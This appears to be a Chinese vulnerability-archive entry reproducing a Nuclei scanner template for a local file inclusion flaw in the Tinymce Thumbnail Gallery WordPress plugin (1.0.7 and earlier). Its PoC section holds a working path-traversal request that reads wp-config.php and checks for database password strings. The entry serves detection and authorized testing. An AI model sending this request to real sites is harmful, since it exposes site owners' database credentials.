---
title: 'wp-tinymce-lfi: Tinymce Thumbnail Gallery <=1.0.7 - Local File Inclusion'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Tinymce Thumbnail Gallery
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-tinymce-lfi.yaml
biupoc_url: https://poc.biu.life/ti/5kEQ42NQn2a4jnNjRrcZlfbVyTG8MFaqztY--m9JU9gy-aZZHo3ABCBX_IQcJT0w1IMNH6RYXsETsavJyDEm1S4Mz5sYVAFQJmyfS3qJLREsobRSF50303y1aQ
references:
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/tinymce-thumbnail-gallery/tinymce-thumbnail-gallery-107-local-file-inclusion
- https://wpscan.com/vulnerability/4a49b023-c1c9-4cc4-a2fd-af5f911bb400/
- https://www.exploit-db.com/exploits/19022
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/tinymce-thumbnail-gallery
- https://s4e.io/tools/tinymce-thumbnail-gallery-local-file-inclusion
---

# wp-tinymce-lfi: Tinymce Thumbnail Gallery <=1.0.7 - Local File Inclusion

> 数据来源：[BiuPoC](https://poc.biu.life/ti/5kEQ42NQn2a4jnNjRrcZlfbVyTG8MFaqztY--m9JU9gy-aZZHo3ABCBX_IQcJT0w1IMNH6RYXsETsavJyDEm1S4Mz5sYVAFQJmyfS3qJLREsobRSF50303y1aQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Tinymce Thumbnail Gallery
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Tinymce Thumbnail Gallery 1.0.7 and before are vulnerable to local file inclusion via download-image.php.

## PoC

```yaml
id: wp-tinymce-lfi

info:
  name: Tinymce Thumbnail Gallery <=1.0.7 - Local File Inclusion
  author: 0x_Akoko
  severity: high
  description: Tinymce Thumbnail Gallery 1.0.7 and before are vulnerable to local file inclusion via download-image.php.
  reference:
    - https://wpscan.com/vulnerability/4a49b023-c1c9-4cc4-a2fd-af5f911bb400
    - http://wordpress.org/extend/plugins/tinymce-thumbnail-gallery/
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N
    cvss-score: 7.5
    cwe-id: CWE-22
  metadata:
    max-request: 1
  tags: wpscan,wordpress,wp-theme,lfi,tinymce,vuln

http:
  - method: GET
    path:
      - '{{BaseURL}}/wp-content/plugins/tinymce-thumbnail-gallery/php/download-image.php?href=../../../../wp-config.php'

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "DB_NAME"
          - "DB_PASSWORD"
        condition: and

      - type: status
        status:
          - 200
# digest: 4a0a00473045022100bb31e0910733198f6ecf63c327b216b73eb7b1686144d30761df4a87c6ec0d200220381947a025d6f293191542b85f1d57a12738daa062ce1c5679f305af9e8671cc:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_wp-tinymce-lfi-tinymce-thumbnail-gallery-1-0-7-local-file-inclusion.yaml`](../../pocs/2025/2025_wp-tinymce-lfi-tinymce-thumbnail-gallery-1-0-7-local-file-inclusion.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-tinymce-lfi.yaml
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/tinymce-thumbnail-gallery/tinymce-thumbnail-gallery-107-local-file-inclusion
- https://wpscan.com/vulnerability/4a49b023-c1c9-4cc4-a2fd-af5f911bb400/
- https://www.exploit-db.com/exploits/19022
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/tinymce-thumbnail-gallery
- https://s4e.io/tools/tinymce-thumbnail-gallery-local-file-inclusion
